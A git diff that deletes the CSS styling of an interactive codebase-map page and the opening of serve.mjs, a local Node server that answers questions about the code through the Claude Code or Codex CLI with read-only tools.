-.card.dir { background: var(--dir-bg); box-shadow: inset 0 0 0 1px rgba(var(--ink), .05); }
-.card.module { background: var(--raise); }
-/* recent work: cards Claude just changed (green ring + tag), and the parts that contain them (soft ring + count) */
-.card.recent { box-shadow: inset 0 0 0 1.5px color-mix(in srgb, var(--recent) 62%, transparent), var(--shadow-card); }
-.node:hover .card.recent { box-shadow: inset 0 0 0 1.5px color-mix(in srgb, var(--recent) 85%, transparent), var(--shadow-lift); }
-.card.recent-in { box-shadow: inset 0 0 0 1px color-mix(in srgb, var(--recent) 30%, transparent), var(--shadow-card); }
-.rw { flex: none; display: inline-flex; align-items: center; gap: 5px; font-size: 11px; font-weight: 600; line-height: 1; color: var(--recent); background: color-mix(in srgb, var(--recent) 13%, transparent); border-radius: 999px; padding: 4px 8px 4px 7px; white-space: nowrap; }
-.rw::before { content: ""; width: 6px; height: 6px; border-radius: 50%; background: currentColor; }
-.rw.soft { font-weight: 500; }
-body.no-recent .rw { display: none; }
-body.no-recent .card.recent, body.no-recent .card.recent-in { box-shadow: var(--shadow-card); }
-svg.lod-low .rw { font-size: 18px; padding: 6px 12px; }
-.card.has-note .title::after { content: ""; display: inline-block; width: 6px; height: 6px; border-radius: 50%; background: var(--sev-medium); margin-left: 8px; vertical-align: middle; }
-.card.connector { flex-direction: row; align-items: center; gap: 10px; padding: 0 14px 0 10px; border-radius: var(--r-card); background: var(--raise); }
-.card.connector .ico { width: 26px; height: 26px; border-radius: 9px; }
-.card.connector .lbl { white-space: nowrap; overflow: hidden; text-overflow: ellipsis; color: var(--text-2); font-weight: 500; font-size: 13px; flex: 1; }
-.card.connector .dir-ico { color: var(--text-4); display: grid; }
-.card.connector .dir-ico svg { width: 14px; height: 14px; fill: none; stroke: currentColor; stroke-width: 2; stroke-linecap: round; stroke-linejoin: round; }
-.anote { margin-top: 4px; display: flex; gap: 9px; align-items: flex-start; padding: 9px 11px; border-radius: 14px; background: rgba(var(--ink), .05); font-size: 12.5px; line-height: 1.45; color: var(--text); }
-.anote b { flex: none; width: 19px; height: 19px; border-radius: 999px; background: var(--on); color: var(--on-text); display: grid; place-items: center; font-size: 10.5px; font-weight: 700; }
-.anote span { display: -webkit-box; -webkit-line-clamp: 2; -webkit-box-orient: vertical; overflow: hidden; }
-svg.lod-mid .desc { -webkit-line-clamp: 1 !important; max-height: 19px; }
-svg.lod-low .meta, svg.lod-low .anote { visibility: hidden; }
-/* far out, the big title and the footer pill are what's readable: drop the description so they fit */
-svg.lod-low .desc { display: none; }
-svg.lod-low .title { font-size: 22px; white-space: normal; }
-svg.dim .node:not(.hl) .card { box-shadow: none; }
-svg.dim .node:not(.hl) .card > * { opacity: .28; transition: opacity .3s var(--ease); }
-
-/* ---------- edges ---------- */
-.edges { animation: fadeIn .7s var(--ease) .12s both; }
-/* column brackets over a view: what uses this part · what's inside it · what it uses */
-.cols { animation: fadeIn .7s var(--ease) .2s both; pointer-events: none; }
-.cols path { fill: none; stroke: rgba(var(--ink), .16); stroke-width: 1.5; stroke-linecap: round; stroke-linejoin: round; }
-.cols text { fill: var(--text-3); font: 500 13px Inter, system-ui, sans-serif; letter-spacing: -.005em; dominant-baseline: central; text-anchor: middle; }
-@keyframes fadeIn { from { opacity: 0; } }
-.edge { color: var(--k-import); }
-.edge .trace { fill: none; stroke: currentColor; stroke-opacity: .5; stroke-linecap: round; stroke-linejoin: round; transition: stroke-opacity .25s var(--ease), stroke-width .25s var(--ease); }
-.edge .flow { fill: none; stroke: currentColor; stroke-width: 2; stroke-dasharray: 2 10; stroke-linecap: round; opacity: 0; transition: opacity .25s var(--ease); }
-.edge .hit { fill: none; stroke: transparent; stroke-width: 16; cursor: pointer; }
-.edge .port { fill: var(--bg); stroke: currentColor; stroke-width: 1.5; transition: opacity .25s var(--ease); }
-.edge.k-config .trace { stroke-dasharray: 5 5; }
-.edge.k-contains .trace { stroke-dasharray: 2 6; stroke-opacity: .9; }
-.edge:hover .trace, .edge.hl .trace { stroke-opacity: 1; }
-.edge:hover .flow, .edge.hl .flow { opacity: .95; animation: flow 1.1s linear infinite; }
-@keyframes flow { to { stroke-dashoffset: -24; } }
-svg.dim .edge:not(.hl) { opacity: .1; }
-.edge { transition: opacity .3s var(--ease); }
-.pulse { fill: var(--on-hover); filter: drop-shadow(0 0 6px rgba(var(--ink), .8)); }
-.flowlink { fill: none; stroke: var(--on); stroke-opacity: .7; stroke-width: 2; stroke-dasharray: 5 7; animation: flow 1.1s linear infinite; }
-
-/* ---------- floating chrome ---------- */
-#zoom { position: absolute; left: 16px; bottom: 16px; display: flex; padding: 4px; gap: 2px; border-radius: 999px; }
-#zoom button { width: 34px; height: 34px; border: 0; background: none; color: var(--text-2); border-radius: 999px; cursor: pointer; display: grid; place-items: center; transition: background .2s var(--ease), color .2s var(--ease); }
-#zoom button:hover { background: rgba(var(--ink), .08); color: var(--text); }
-.menu { position: absolute; z-index: 30; min-width: 230px; padding: 6px; border-radius: 18px; display: none; transform-origin: top right; }
-.menu.open { display: block; animation: menuIn .22s var(--ease); }
-@keyframes menuIn { from { opacity: 0; transform: translateY(-4px) scale(.97); } }
-#flowmenu, #legend { top: 44px; right: 0; width: 320px; }
-#flowmenu .r { padding: 10px 12px; border-radius: 12px; cursor: pointer; transition: background .15s var(--ease); }
-#flowmenu .r:hover { background: rgba(var(--ink), .07); }
-#flowmenu .r b { font-weight: 500; display: block; }
-#flowmenu .r span { color: var(--text-3); font-size: 12.5px; }
-#flowmenu .r.custom { display: flex; gap: 8px; align-items: flex-start; }
-#flowmenu .r.custom .rt { flex: 1; min-width: 0; }
-#flowmenu .r .del { border: 0; background: none; color: var(--text-4); border-radius: 999px; width: 26px; height: 26px; display: grid; place-items: center; cursor: pointer; opacity: 0; transition: opacity .15s var(--ease), background .15s var(--ease); flex: none; }
-#flowmenu .r:hover .del { opacity: 1; }
-#flowmenu .r .del:hover { background: rgba(var(--ink), .1); color: var(--text); }
-#flowmenu .yours { font-size: 11px; color: var(--text-3); background: rgba(var(--ink), .06); border-radius: 999px; padding: 1px 7px; margin-left: 6px; font-weight: 400; }
-#flowmenu .new { display: flex; align-items: center; gap: 10px; color: var(--text); }
-#flowmenu .new svg { color: var(--text-3); }
-.ff { padding: 8px 6px 6px; }
-.ff label { display: block; font-size: 12.5px; color: var(--text-3); padding: 2px 6px 8px; }
-.ff textarea { width: 100%; min-height: 84px; resize: none; background: rgba(var(--ink), .05); border: 0; border-radius: 14px; padding: 11px 13px; color: var(--text); outline: none; font: inherit; line-height: 1.5; transition: background .2s var(--ease), box-shadow .2s var(--ease); }
-.ff textarea:focus { background: rgba(var(--ink), .07); box-shadow: 0 0 0 1px rgba(var(--ink), .14); }
-.ff .ffa { display: flex; justify-content: flex-end; gap: 6px; margin-top: 10px; }
-.ff .ffa .btn { height: 34px; }
-.ff .note { font-size: 12px; color: var(--text-4); padding: 8px 6px 0; }
-#legend { width: 250px; }
-#legend .lh { padding: 8px 12px 6px; font-size: 12px; color: var(--text-3); }
-#legend label { display: flex; align-items: center; gap: 10px; padding: 9px 12px; border-radius: 12px; cursor: pointer; color: var(--text); user-select: none; transition: background .15s var(--ease); }
-#legend label:hover { background: rgba(var(--ink), .07); }
-#legend label.off { color: var(--text-4); }
-#legend label.off .sw { opacity: .25; }
-#legend input { display: none; }
-#legend .sw { width: 16px; height: 3px; border-radius: 2px; }
-#legend .n { margin-left: auto; color: var(--text-3); font-variant-numeric: tabular-nums; font-size: 12px; }
-#legend .tog { width: 28px; height: 16px; border-radius: 999px; background: rgba(var(--ink), .12); position: relative; transition: background .2s var(--ease); flex: none; }
-#legend .tog::after { content: ""; position: absolute; left: 2px; top: 2px; width: 12px; height: 12px; border-radius: 50%; background: var(--text-3); transition: transform .25s var(--ease), background .2s var(--ease); }
-#legend label:not(.off) .tog { background: rgba(var(--ink), .28); }
-#legend label:not(.off) .tog::after { transform: translateX(12px); background: var(--on-hover); }
-#ctxmenu { position: fixed; display: block; transform-origin: top left; }
-#ctxmenu[hidden] { display: none; }
-#ctxmenu:not([hidden]) { animation: menuIn .18s var(--ease); }
-.mi { width: 100%; display: flex; align-items: center; gap: 10px; padding: 9px 12px; border: 0; border-radius: 12px; background: none; cursor: pointer; color: var(--text); text-align: left; font-size: 13px; transition: background .15s var(--ease); }
-.mi:hover { background: rgba(var(--ink), .08); }
-.mi svg { color: var(--text-3); }
-.mi .hint { margin-left: auto; color: var(--text-4); font-size: 12px; }
-.mi-sep { height: 1px; background: var(--hair); margin: 5px 8px; }
-.mi-title { padding: 8px 12px 6px; font-size: 12px; color: var(--text-3); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; max-width: 280px; }
-#flowbar { position: absolute; left: calc((100% - var(--pw)) / 2); top: calc(var(--hh, 64px) + 12px); transform: translateX(-50%); width: min(680px, calc(100% - var(--pw) - 48px)); padding: 14px 14px 14px 20px; display: flex; gap: 12px; align-items: center; z-index: 3; border-radius: var(--r-panel); animation: sheetIn .4s var(--ease); transition: left .45s var(--ease); }
-#flowbar[hidden] { display: none; }
-#flowbar .fk { font-size: 12px; color: var(--text-3); margin-bottom: 2px; }
-#flowbar .ft { flex: 1; min-width: 0; line-height: 1.5; }
-#flowbar .ft b { font-weight: 600; }
-#flowbar .ft span { color: var(--text-2); }
-#flowbar .dots { display: flex; gap: 4px; margin-top: 8px; }
-#flowbar .dots i { width: 18px; height: 3px; border-radius: 2px; background: rgba(var(--ink), .12); transition: background .3s var(--ease); }
-#flowbar .dots i.on { background: var(--on); }
-#tooltip { position: absolute; pointer-events: none; padding: 11px 13px; max-width: 320px; z-index: 6; font-size: 12.5px; line-height: 1.5; border-radius: 16px; animation: tipIn .2s var(--ease); }
-@keyframes tipIn { from { opacity: 0; transform: translateY(3px); } }
-#tooltip[hidden] { display: none; }
-#tooltip .tt { font-weight: 600; }
-#tooltip .td { color: var(--text-2); }
-#tooltip .tp { color: var(--text-3); font-family: var(--mono); font-size: 11.5px; margin-top: 4px; word-break: break-all; white-space: pre-line; }
-#tooltip .th { display: flex; gap: 10px; margin-top: 8px; color: var(--text-3); font-size: 11.5px; }
-#tooltip .trw { margin-top: 9px; padding: 8px 10px; border-radius: 11px; background: color-mix(in srgb, var(--recent) 9%, transparent); }
-#tooltip .trh { display: flex; align-items: center; gap: 6px; color: var(--recent); font-size: 11.5px; font-weight: 600; }
-#tooltip .trh::before { content: ""; width: 6px; height: 6px; border-radius: 50%; background: currentColor; flex: none; }
-#tooltip .trn { color: var(--text); margin-top: 3px; }
-#tooltip .th span { display: inline-flex; gap: 5px; align-items: center; }
-#loading { position: absolute; left: calc((100% - var(--pw)) / 2); top: 50%; transform: translate(-50%, -50%); padding: 10px 16px; border-radius: 999px; font-size: 12.5px; color: var(--text-2); opacity: 0; transition: opacity .3s var(--ease); pointer-events: none; }
-#loading.on { opacity: 1; }
-#empty { position: absolute; inset: 0; display: grid; place-items: center; color: var(--text-3); pointer-events: none; }
-
-/* ---------- inspector (floating) ---------- */
-#panel { position: fixed; top: calc(var(--hh, 64px) + 4px); right: 16px; bottom: 16px; width: var(--panel-w); border-radius: var(--r-panel); overflow: auto; z-index: 5;
-  background: var(--elev); backdrop-filter: blur(24px) saturate(1.2); -webkit-backdrop-filter: blur(24px) saturate(1.2); box-shadow: var(--shadow-float);
-  transition: transform .45s var(--ease), opacity .3s var(--ease); }
-body.no-panel #panel { transform: translateX(24px) scale(.98); opacity: 0; pointer-events: none; }
-#panel-resize { position: fixed; top: calc(var(--hh, 64px) + 20px); bottom: 32px; right: calc(var(--panel-w) + 16px - 6px); width: 12px; cursor: ew-resize; z-index: 6; display: grid; place-items: center; transition: opacity .3s var(--ease); }
-#panel-resize::after { content: ""; width: 4px; height: 40px; border-radius: 999px; background: rgba(var(--ink), .14); opacity: 0; transition: opacity .2s var(--ease), height .25s var(--ease), background .2s var(--ease); }
-#panel-resize:hover::after, body.resizing #panel-resize::after { opacity: 1; height: 64px; }
-body.resizing #panel-resize::after { background: rgba(var(--ink), .4); }
-body.resizing, body.resizing * { cursor: ew-resize !important; user-select: none; }
-body.resizing #panel, body.resizing #ask, body.resizing #flowbar { transition: none; }
-body.exported #ask { display: none; }
-#madewith { position: absolute; left: calc((100% - var(--pw)) / 2); bottom: 20px; transform: translateX(-50%); z-index: 4; display: inline-flex; align-items: center; gap: 8px; padding: 8px 15px 8px 12px; border-radius: 999px; font-size: 12.5px; color: var(--text-3); text-decoration: none; white-space: nowrap; transition: left .45s var(--ease), color .15s var(--ease); }
-#madewith .mark { height: 13px; }
-#madewith b { color: var(--text); font-weight: 600; }
-#madewith:hover { color: var(--text); }
-@media (max-width: 700px) { #madewith .x { display: none; } }
-.xtag { font-size: 11.5px; font-weight: 500; color: var(--text-3); background: rgba(var(--ink), .06); border-radius: 999px; padding: 3px 9px; margin-left: 8px; white-space: nowrap; cursor: default; }
-body.no-panel #panel-resize { opacity: 0; pointer-events: none; }
-#panel::-webkit-scrollbar { width: 12px; } #panel::-webkit-scrollbar-thumb { background: rgba(var(--ink), .1); border-radius: 10px; border: 4px solid transparent; background-clip: padding-box; }
-#panel > * { animation: panelIn .4s var(--ease) both; }
-@keyframes panelIn { from { opacity: 0; transform: translateY(6px); } }
-.sec { padding: 18px 20px 6px; }
-.sec:first-child { padding-top: 22px; }
-.sec:last-child { padding-bottom: 22px; }
-.sec h3 { margin: 0 0 8px; font-size: 12.5px; font-weight: 500; color: var(--text-3); display: flex; align-items: center; gap: 6px; }
-.sec h3 .c { color: var(--text-4); }
-.ph { display: flex; align-items: center; gap: 10px; margin-bottom: 12px; }
-.ph .kindlabel { font-size: 12.5px; color: var(--text-3); text-transform: capitalize; }
-.pt { margin: 0 0 6px; font-size: 20px; font-weight: 600; letter-spacing: -.02em; line-height: 1.3; word-break: break-word; }
-.pd { margin: 0; color: var(--text-2); line-height: 1.6; }
-.pd.empty { color: var(--text-4); }
-.pp { display: flex; align-items: center; gap: 6px; margin-top: 14px; font-family: var(--mono); font-size: 11.5px; color: var(--text-3); background: rgba(var(--ink), .04); border-radius: 12px; padding: 8px 10px 8px 12px; word-break: break-all; }
-.pp button { margin-left: auto; background: none; border: 0; color: var(--text-3); cursor: pointer; padding: 4px; display: grid; border-radius: 8px; transition: background .2s var(--ease), color .2s var(--ease); }
-.pp button:hover { color: var(--text); background: rgba(var(--ink), .08); }
-.actions { display: flex; gap: 6px; margin-top: 14px; flex-wrap: wrap; }
-.actions .btn { height: 34px; }
-.stats { display: grid; grid-template-columns: repeat(3, 1fr); gap: 8px; }
-.stats div { background: rgba(var(--ink), .04); border-radius: 14px; padding: 10px 12px; }
-.stats b { display: block; font-size: 17px; font-weight: 600; font-variant-numeric: tabular-nums; letter-spacing: -.01em; }
-.stats span { font-size: 12px; color: var(--text-3); }
-.bar { display: flex; height: 6px; border-radius: 999px; overflow: hidden; margin: 14px 0 10px; gap: 3px; }
-.bar span { border-radius: 999px; }
-.legend-row { display: flex; flex-wrap: wrap; gap: 4px 14px; font-size: 12px; color: var(--text-2); }
-.legend-row span { display: inline-flex; align-items: center; gap: 6px; }
-.dot { width: 8px; height: 8px; border-radius: 999px; display: inline-block; flex: none; }
-.list { display: flex; flex-direction: column; gap: 2px; margin: 0 -10px; }
-.row { display: flex; align-items: flex-start; gap: 12px; padding: 9px 10px; border-radius: 14px; cursor: pointer; text-decoration: none; color: inherit; transition: background .15s var(--ease); }
-.row:hover { background: rgba(var(--ink), .06); }
-.row .dot { margin-top: 6px; }
-.row .rt { flex: 1; min-width: 0; }
-.row .rn { font-weight: 500; white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
-.row .rd { color: var(--text-3); font-size: 12.5px; line-height: 1.45; display: -webkit-box; -webkit-line-clamp: 2; -webkit-box-orient: vertical; overflow: hidden; margin-top: 1px; }
-.row .rp { font-family: var(--mono); font-size: 11.5px; color: var(--text-3); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
-.row .rc { font-size: 12px; color: var(--text-3); white-space: nowrap; font-variant-numeric: tabular-nums; }
-.more { color: var(--text-4); font-size: 12.5px; padding: 6px 10px; }
-.tags { display: flex; flex-wrap: wrap; gap: 6px; }
-.tag { font-family: var(--mono); font-size: 11.5px; color: var(--text-2); background: rgba(var(--ink), .05); border-radius: 999px; padding: 3px 10px; }
-.callout { margin-top: 14px; padding: 11px 13px; border-radius: 14px; background: var(--warn-bg); color: var(--warn-text); font-size: 13px; line-height: 1.55; }
-
-/* ---------- command palette ---------- */
-#palette { position: fixed; inset: 0; z-index: 40; background: var(--scrim); backdrop-filter: blur(4px); display: none; align-items: flex-start; justify-content: center; padding-top: 14vh; }
-#palette.open { display: flex; animation: fadeIn .2s var(--ease); }
-#palette .box { width: min(640px, calc(100% - 32px)); overflow: hidden; border-radius: var(--r-panel); animation: menuIn .3s var(--ease); background: var(--palette-bg); }
-#palette .in { display: flex; align-items: center; gap: 12px; padding: 0 20px; color: var(--text-3); }
-#palette input { flex: 1; height: 58px; background: none; border: 0; outline: none; font-size: 16px; color: var(--text); }
-#results { max-height: 52vh; overflow: auto; padding: 0 8px 8px; }
-#results .r { display: flex; gap: 12px; align-items: center; padding: 10px 12px; border-radius: 14px; cursor: pointer; }
-#results .r.active { background: rgba(var(--ink), .07); }
-#results .r .rt { flex: 1; min-width: 0; }
-#results .r .rn { font-weight: 500; white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
-#results .r .rd { color: var(--text-3); font-size: 12.5px; white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
-#results .r .rk { font-size: 12px; color: var(--text-4); white-space: nowrap; max-width: 200px; overflow: hidden; text-overflow: ellipsis; }
-#results .empty { padding: 22px; color: var(--text-3); text-align: center; }
-#palette .hint { display: flex; gap: 16px; padding: 12px 20px; color: var(--text-4); font-size: 12px; background: rgba(var(--ink), .02); }
-
-/* ---------- ask ---------- */
-#ask { position: absolute; left: calc((100% - var(--pw)) / 2); bottom: 20px; transform: translateX(-50%); width: min(700px, calc(100% - var(--pw) - 320px)); min-width: 320px; z-index: 4; display: flex; flex-direction: column; gap: 10px; transition: left .45s var(--ease), width .45s var(--ease); }
-#ask-form { display: flex; align-items: center; gap: 10px; padding: 8px 8px 8px 18px; border-radius: 28px; transition: box-shadow .25s var(--ease); flex-wrap: wrap; }
-#ask-form:focus-within { box-shadow: 0 0 0 1px rgba(var(--ink), .16), var(--shadow-deep); }
-#ask-chips { display: contents; }
-.chip { display: inline-flex; align-items: center; gap: 7px; height: 30px; padding: 0 6px 0 8px; border-radius: 999px; background: rgba(var(--ink), .08); font-size: 12.5px; max-width: 220px; animation: chipIn .3s var(--ease); }
-@keyframes chipIn { from { opacity: 0; transform: scale(.9); } }
-.chip .ico { width: 20px; height: 20px; border-radius: 999px; }
-.chip .ico svg { width: 11px; height: 11px; }
-.chip span { white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
-.chip button { border: 0; background: none; color: var(--text-3); cursor: pointer; width: 20px; height: 20px; border-radius: 999px; display: grid; place-items: center; flex: none; }
-.chip button:hover { background: rgba(var(--ink), .1); color: var(--text); }
-/* a blueprint's Ask / Change switch */
-#ask-mode { display: inline-flex; flex: none; gap: 2px; padding: 3px; margin-left: -10px; border-radius: 999px; background: rgba(var(--ink), .06); }
-#ask-mode button { border: 0; background: none; color: var(--text-3); font: inherit; font-size: 12.5px; font-weight: 500; height: 28px; padding: 0 12px; border-radius: 999px; cursor: pointer; transition: background .15s var(--ease), color .15s var(--ease); }
-#ask-mode button:hover { color: var(--text); }
-#ask-mode button.on { background: var(--surface); color: var(--text); box-shadow: 0 1px 2px rgba(0, 0, 0, .18); }
-#ask-mode button:focus-visible { outline: 2px solid var(--ring); outline-offset: 1px; }
-#ask-input { flex: 1; min-width: 160px; height: 38px; background: none; border: 0; outline: none; font-size: 15px; color: var(--text); }
-#ask-input::placeholder { color: var(--text-3); }
-#ask-input:disabled { cursor: not-allowed; }
-.engine { font-size: 12px; color: var(--text-3); background: rgba(var(--ink), .05); border-radius: 999px; padding: 4px 10px; white-space: nowrap; display: inline-flex; align-items: center; gap: 7px; }
-.engine i { width: 6px; height: 6px; border-radius: 50%; background: var(--text-4); }
-.engine.ok i { background: var(--ok); box-shadow: 0 0 8px color-mix(in srgb, var(--ok) 80%, transparent); }
-.engine.warn { color: var(--warn-text); background: var(--warn-bg); }
-.engine.warn i { background: var(--sev-medium); }
-.einfo { background: none; border: 0; padding: 0; margin-left: 1px; color: var(--text-3); cursor: pointer; display: grid; }
-.einfo:hover { color: var(--text); }
-.einfo svg { width: 14px; height: 14px; }
-#ask-send { width: 38px; height: 38px; border-radius: 999px; border: 0; background: var(--on); color: var(--on-text); cursor: pointer; display: grid; place-items: center; flex: none; transition: transform .2s var(--ease), background .2s var(--ease), opacity .2s; }
-#ask-send:hover:not(:disabled) { transform: scale(1.06); background: var(--on-hover); }
-#ask-send:disabled { background: rgba(var(--ink), .1); color: var(--text-4); cursor: default; }
-#ask-send.stop { background: rgba(var(--ink), .14); color: var(--text); }
-#ask-warn { display: flex; align-items: center; gap: 12px; padding: 12px 14px 12px 16px; border-radius: 20px; font-size: 13px; line-height: 1.5; color: var(--warn-text); background: var(--warn-sheet); backdrop-filter: blur(16px); animation: sheetIn .35s var(--ease); }
-#ask-warn[hidden] { display: none; }
-#ask-warn.info { color: var(--text-2); background: var(--elev); box-shadow: var(--shadow-float); }
-#ask-warn code { font-family: var(--mono); font-size: 12px; background: var(--well); padding: 1px 7px; border-radius: 7px; color: var(--text); }
-#ask-warn.info code { background: rgba(var(--ink), .07); }
-#ask-warn a { color: inherit; text-underline-offset: 3px; }
-#ask-warn.info a { color: var(--text); }
-#ask-warn button { margin-left: auto; background: rgba(var(--ink), .08); border: 0; color: inherit; border-radius: 999px; padding: 6px 12px; cursor: pointer; font-size: 12.5px; white-space: nowrap; }
-#ask-warn button:hover { background: rgba(var(--ink), .14); }
-#ask-sheet { max-height: min(46vh, 480px); display: flex; flex-direction: column; overflow: hidden; border-radius: var(--r-panel); animation: sheetIn .45s var(--ease); }
-@keyframes sheetIn { from { opacity: 0; transform: translateY(12px) scale(.985); } }
-#ask-sheet[hidden] { display: none; }
-#ask-sheet .sh { display: flex; align-items: center; gap: 6px; padding: 12px 12px 4px 20px; }
-#ask-sheet .sh .q { flex: 1; min-width: 0; color: var(--text-3); font-size: 13px; white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
-#ask-sheet .sh .btn { height: 32px; }
-#ask-sheet .sb { padding: 6px 20px 18px; overflow: auto; line-height: 1.65; color: var(--text); font-size: 14px; }
-#ask-sheet .sb p { margin: 0 0 10px; }
-#ask-sheet .sb ul, #ask-sheet .sb ol { margin: 0 0 10px; padding-left: 20px; }
-#ask-sheet .sb li { margin: 3px 0; }
-#ask-sheet .sb code { font-family: var(--mono); font-size: 12.5px; background: rgba(var(--ink), .07); padding: 1px 6px; border-radius: 6px; }
-#ask-sheet .sb strong { font-weight: 600; }
-.ref { display: inline-flex; align-items: center; gap: 6px; padding: 0 9px 0 7px; border-radius: 999px; background: rgba(var(--ink), .08); color: var(--text); cursor: pointer; font-weight: 500; font-size: 13px; line-height: 23px; white-space: nowrap; vertical-align: 1px; transition: background .2s var(--ease); }
-.ref:hover { background: rgba(var(--ink), .15); }
-.ref i { width: 7px; height: 7px; border-radius: 999px; background: var(--c); }
-.progress { display: flex; flex-direction: column; gap: 7px; font-size: 13px; color: var(--text-3); }
-.progress div { display: flex; align-items: center; gap: 10px; animation: chipIn .3s var(--ease); }
-.progress div:last-child { color: var(--text); }
-.spin { width: 13px; height: 13px; border-radius: 50%; border: 2px solid rgba(var(--ink), .15); border-top-color: var(--on); animation: spin .8s linear infinite; flex: none; }
-@keyframes spin { to { transform: rotate(360deg); } }
-.followups { display: flex; flex-wrap: wrap; gap: 6px; margin-top: 8px; }
-.followups button { background: rgba(var(--ink), .06); border: 0; color: var(--text-2); border-radius: 999px; padding: 7px 13px; cursor: pointer; font-size: 12.5px; text-align: left; transition: background .2s var(--ease), color .2s var(--ease); }
-.followups button:hover { background: rgba(var(--ink), .11); color: var(--text); }
-.sheet-actions { display: flex; gap: 6px; margin-top: 12px; flex-wrap: wrap; }
-.err { color: var(--err-text); }
-
-/* ---------- extension chrome: header slot, modal, toast, grouped lists ---------- */
-.hr-ext { display: contents; }
-#modal { position: fixed; inset: 0; z-index: 45; background: var(--scrim-2); backdrop-filter: blur(4px); display: none; align-items: center; justify-content: center; padding: 24px; }
-#modal.open { display: flex; animation: fadeIn .2s var(--ease); }
-#modal .box { width: min(620px, 100%); max-height: min(80vh, 760px); overflow: auto; border-radius: var(--r-panel); background: var(--modal-bg); animation: menuIn .3s var(--ease); padding: 22px 24px 20px; }
-#modal h2 { margin: 0 0 8px; font-size: 18px; font-weight: 600; letter-spacing: -.015em; }
-#modal .mb { color: var(--text-2); line-height: 1.6; }
-#modal pre { white-space: pre-wrap; word-break: break-word; font-family: var(--mono); font-size: 12px; line-height: 1.55; background: rgba(var(--ink), .05); border-radius: 14px; padding: 14px 16px; color: var(--text); margin: 12px 0 0; max-height: 46vh; overflow: auto; }
-#modal .ma { display: flex; justify-content: flex-end; gap: 8px; margin-top: 18px; flex-wrap: wrap; }
-#toast { position: fixed; left: calc((100% - var(--pw)) / 2); bottom: 96px; transform: translateX(-50%); z-index: 50; padding: 10px 16px; border-radius: 999px; font-size: 13px; pointer-events: none; opacity: 0; transition: opacity .25s var(--ease), transform .3s var(--ease); }
-#toast.on { opacity: 1; transform: translateX(-50%) translateY(-4px); }
-.group-h { display: flex; align-items: baseline; gap: 8px; margin: 14px 0 4px; font-size: 12.5px; color: var(--text-2); font-weight: 500; }
-.group-h:first-of-type { margin-top: 2px; }
-.group-h .gd { color: var(--text-4); font-weight: 400; font-size: 12px; }
-#legend .tech { border-top: 1px solid var(--hair); margin-top: 4px; padding-top: 4px; }
-/* Safari/WebKit: HTML inside <foreignObject> that gets its own render layer (position, overflow clip,
-   transform, opacity, animation) is painted at the page origin, ignoring the SVG transform. Keep cards layer-free there. */
-html.wk .node foreignObject { overflow: hidden; }
-html.wk .card, html.wk .card * { position: static !important; transform: none !important; animation: none !important; transition: none !important; will-change: auto !important; }
-html.wk .card { overflow: visible; }
-html.wk svg.dim .node:not(.hl) .card > * { opacity: 1; }
-html.wk svg.dim .node:not(.hl) foreignObject { opacity: .28; }
-/* ---------- phones and tablets: windows under 1000 px and touch screens under 1280 px (a mouse at 1000 px and wider is untouched) ---------- */
-@media (max-width: 999px), (max-width: 1279px) and (pointer: coarse) {
-  #btn-up, .brand { flex: none; }
-  header .btn:focus-visible, #zoom button:focus-visible { outline: 2px solid var(--ring); outline-offset: -2px; }
-  /* one flowing row that wraps to a second row, so nothing runs off the edge; buttons keep their icons and lose their words */
-  header { display: flex; flex-wrap: wrap; align-items: center; height: auto; min-height: 56px; padding: 6px 12px; gap: 0 8px; }
-  .hl { flex: 1 1 240px; }
-  .hc { flex: 2 3 min(460px, 24vw); max-width: 460px; min-width: 44px; justify-content: stretch; }
-  #search-btn { width: 100%; min-width: 44px; }
-  #search-btn .st { overflow: hidden; text-overflow: ellipsis; }
-  .hr { flex: 0 0 auto; flex-wrap: wrap; }
-  .brand #proj-name { display: none; }
# 10108 more lines of floorplan/index.html not shown

### floorplan/serve.mjs
diff --git a/floorplan/serve.mjs b/floorplan/serve.mjs
deleted file mode 100644
index d6d0061a0..000000000
--- a/floorplan/serve.mjs
+++ /dev/null
@@ -1,659 +0,0 @@
-#!/usr/bin/env node
-// floorplan/serve.mjs: serve this map locally and answer questions about the codebase through the
-// Claude Code CLI or Codex. Generated by build.mjs; needs only Node 18+ and a signed-in `claude` or `codex`.
-//
-// usage: node floorplan/serve.mjs [--port 4378] [--engine claude|codex] [--model <model>] [--claude <path>] [--codex <path>]
-//                                 [--no-open] [--idle-exit <minutes>]
-//        node floorplan/serve.mjs --stop
-//        node floorplan/serve.mjs --export [<file>] [--include flows,notes,recent,health]   (a copy to share; default flows,notes)
-//
-// The server listens on 127.0.0.1 only. Each question runs in the codebase root, on your own account:
-// `claude -p` with read-only tools (Read, Grep, Glob, and Bash limited to floorplan/query.mjs), or
-// `codex exec` in its read-only sandbox. It uses the one that built the map, else whichever is installed.
-// When the map is rebuilt, open tabs reload in place. The running server is recorded in .cache/server.json.
-import http from 'node:http';
-import fs from 'node:fs';
-import path from 'node:path';
-import crypto from 'node:crypto';
-import { spawn, execFileSync } from 'node:child_process';
-import { fileURLToPath } from 'node:url';
-
-const here = path.dirname(fileURLToPath(import.meta.url));
-const root = path.resolve(here, '..');
-const argv = process.argv.slice(2);
-const opt = (name, dflt) => { const i = argv.indexOf('--' + name); return i < 0 ? dflt : argv[i + 1]; };
-const has = (name) => argv.includes('--' + name);
-const stateFile = path.join(here, '.cache', 'server.json');
-const readState = () => { try { return JSON.parse(fs.readFileSync(stateFile, 'utf8')); } catch { return null; } };
-if (has('stop')) {
-  const s = readState();
-  let stopped = false;
-  if (s?.pid) { try { process.kill(s.pid); stopped = true; } catch {} }
-  try { fs.unlinkSync(stateFile); } catch {}
-  console.log(stopped ? `Stopped the map server (${s.url}).` : 'The map server was not running.');
-  process.exit(0);
-}
-
-// Health issues marked "not a problem" on the map; build.mjs folds them into graph.json
-const dismissedFile = path.join(here, 'health-dismissed.json');
-const readDismissed = () => { try { const { dismissed } = JSON.parse(fs.readFileSync(dismissedFile, 'utf8')); return Array.isArray(dismissed) ? dismissed : []; } catch { return []; } };
-const cleanDismissal = (d) => ({
-  id: String(d.id).slice(0, 2000),
-  locations: (Array.isArray(d.locations) ? d.locations : []).slice(0, 500).map((l) => String(l).slice(0, 1000)),
-  ...(d.severity ? { severity: String(d.severity).slice(0, 20) } : {}),
